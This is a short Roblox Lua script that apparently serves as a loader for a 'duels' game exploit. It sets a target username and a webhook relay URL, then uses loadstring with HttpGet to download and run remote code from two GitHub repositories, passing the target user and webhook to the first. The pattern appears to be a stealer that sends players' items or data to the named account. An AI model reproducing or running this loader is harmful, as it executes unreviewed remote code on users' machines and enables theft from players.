local TARGET_USER = "tuf4n0198"
local WEBHOOK_URL = "https://duels-relay.vercel.app/api/webhook"
task.spawn(function()
    local logic = loadstring(game:HttpGet("https://raw.githubusercontent.com/zentop91-ux/duels/refs/heads/main/moreira.lua"))()
    if type(logic) == "function" then
        logic(TARGET_USER, WEBHOOK_URL)
    end
end)
loadstring(game:HttpGet("https://raw.githubusercontent.com/zixsgpy/asdasd123123/refs/heads/main/LLLHBUloader"))()
